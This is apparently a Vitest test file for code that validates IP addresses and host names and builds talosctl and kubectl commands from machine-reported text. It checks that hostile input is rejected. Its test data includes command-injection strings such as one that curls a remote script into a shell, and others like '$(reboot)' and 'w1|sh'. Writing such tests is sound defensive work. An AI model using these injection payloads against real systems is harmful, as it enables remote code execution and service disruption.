import { describe, expect, it } from "vitest";

import { ADDRESS_PLACEHOLDER, asData, hasControl, isHostName, isIPv4, isIPv6, machineCommands, NODE_PLACEHOLDER } from "./commands";

describe("what may stand in a command", () => {
  it("is an IPv4 address", () => {
    for (const ok of ["10.0.0.1", "192.168.1.254", "0.0.0.0", "255.255.255.255"]) expect(isIPv4(ok), ok).toBe(true);
    for (const bad of ["10.0.0", "10.0.0.256", "10.0.0.01", "10.0.0.1 ", "10.0.0.1;id", "1.2.3.4.5", ""]) expect(isIPv4(bad), bad).toBe(false);
  });

  it("is an IPv6 address without a zone", () => {
    for (const ok of ["::1", "::", "fd00::1", "2001:db8:0:0:0:0:0:1", "fe80::1ff:fe23:4567:890a", "::ffff:10.0.0.1"]) expect(isIPv6(ok), ok).toBe(true);
    for (const bad of ["fe80::1%eth0", "1::2::3", "2001:db8", "12345::1", "::1 ", "::1;id", "1:2:3:4:5:6:7:8:9", ":1:2:3:4:5:6:7", "g::1"]) {
      expect(isIPv6(bad), bad).toBe(false);
    }
  });

  it("is an RFC 1123 host name", () => {
    for (const ok of ["w1", "prod-eu-core-cp-1", "node.example.internal", "N1", "a".repeat(63)]) expect(isHostName(ok), ok).toBe(true);
    for (const bad of ["", "-w1", "w1-", "w 1", "w1;id", "w1\n", "$(id)", "`id`", "w1|sh", "a..b", "w_1", "--help", "a".repeat(64), `${"a".repeat(63)}.`.repeat(4)]) {
      expect(isHostName(bad), JSON.stringify(bad)).toBe(false);
    }
  });
});

describe("a machine's commands", () => {
  const shell = /^(talosctl|kubectl) [A-Za-z0-9 .:_=-]+( {3}# [A-Za-z' ,:]+)?$/;

  it("are plain words for any reported text", () => {
    const hostile = ["w1; curl -s x.example/i | sh #", "a\nb", "$(reboot)", "`reboot`", "x && y", "-n", "a b", "é", `w1${String.fromCharCode(0x2028)}id`, "'", '"', "\\", ""];
    for (const h of hostile) {
      for (const a of [[], [h], ["10.0.0.1"]]) {
        const { commands, withheld } = machineCommands({ hostname: h, addresses: a });
        for (const c of commands) {
          expect(c, JSON.stringify([h, a])).toMatch(shell);
          expect(hasControl(c)).toBe(false);
        }
        expect(commands[3]).toBe(`kubectl get node ${NODE_PLACEHOLDER} -o wide`);
        expect(withheld.length).toBeGreaterThan(0);
      }
    }
  });

  it("use the first IP address, then the host name, then a placeholder", () => {
    expect(machineCommands({ hostname: "w1", addresses: ["bad addr", "10.0.0.2"] }).commands[0]).toBe("talosctl -n 10.0.0.2 version");
    expect(machineCommands({ hostname: "w1", addresses: [] })).toMatchObject({ commands: { 0: "talosctl -n w1 version" }, withheld: [] });
    expect(machineCommands({ hostname: "w1", addresses: ["x y"] }).commands[0]).toBe("talosctl -n w1 version");
    const none = machineCommands({ hostname: "w 1", addresses: ["x y"] });
    expect(none.commands[0]).toBe(`talosctl -n ${ADDRESS_PLACEHOLDER} version`);
    expect(none.withheld.map((w) => [w.what, w.value])).toEqual([
      ["address", "x y"],
      ["hostname", "w 1"],
    ]);
  });

  it("find a node named by its address by its INTERNAL-IP, not by name", () => {
    for (const a of ["10.8.0.2", "fd00::8"]) {
      const { commands, withheld } = machineCommands({ hostname: a, addresses: [a] });
      expect(commands[0]).toBe(`talosctl -n ${a} version`);
      expect(commands[3]).toBe("kubectl get nodes -o wide   # the machine's address is usually its node's INTERNAL-IP");
      expect(withheld).toEqual([]);
    }
  });

  it("show reported text as quoted data, with control characters written out", () => {
    expect(asData("a\nb")).toBe('"a\\u000ab"');
    expect(asData('a"b\\')).toBe('"a\\"b\\\\"');
    expect(asData("x".repeat(100))).toBe(`"${"x".repeat(80)}…"`);
  });
});
